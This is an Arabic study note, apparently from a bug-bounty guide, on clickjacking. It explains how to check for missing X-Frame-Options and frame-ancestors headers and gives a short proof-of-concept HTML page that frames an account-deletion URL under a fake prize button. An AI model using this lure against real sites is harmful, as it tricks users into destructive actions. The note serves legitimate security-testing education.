> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[08-client-side-vulnerabilities/README|💻 ثغرات جانب العميل]] / [[08-client-side-vulnerabilities/03-open-redirect-and-clickjacking/README|📁 03-open-redirect-and-clickjacking]]

---

# 🖼️ اختطاف النقرات وكتابة صفحة الـ PoC (Clickjacking)

> **المرحلة**: 08.3 | **الخطورة**: Low / Medium | **متوسط المكافأة**: $300 - $1,500

---

## ⚡ فحص الحماية في الترويسات
افحص استجابة الصفحات الحساسة (مثل صفحة حذف الحساب، أو صفحة تحويل الأموال):
- هل ترويسة `X-Frame-Options: DENY` أو `SAMEORIGIN` مفقودة؟
- هل ترويسة `Content-Security-Policy: frame-ancestors ...` مفقودة؟

إذا كانتا مفقودتين، فيمكن تضمين الصفحة في `iframe` شفاف وخداع المستخدم للنقر عليه:
```html
<iframe src="https://target.com/account/delete" style="opacity: 0.1; position: absolute; top:0; left:0; width:500px; height:500px;"></iframe>
<button style="position: absolute; top: 100px; left: 100px;">اضغط هنا لربح جائزة!</button>
```
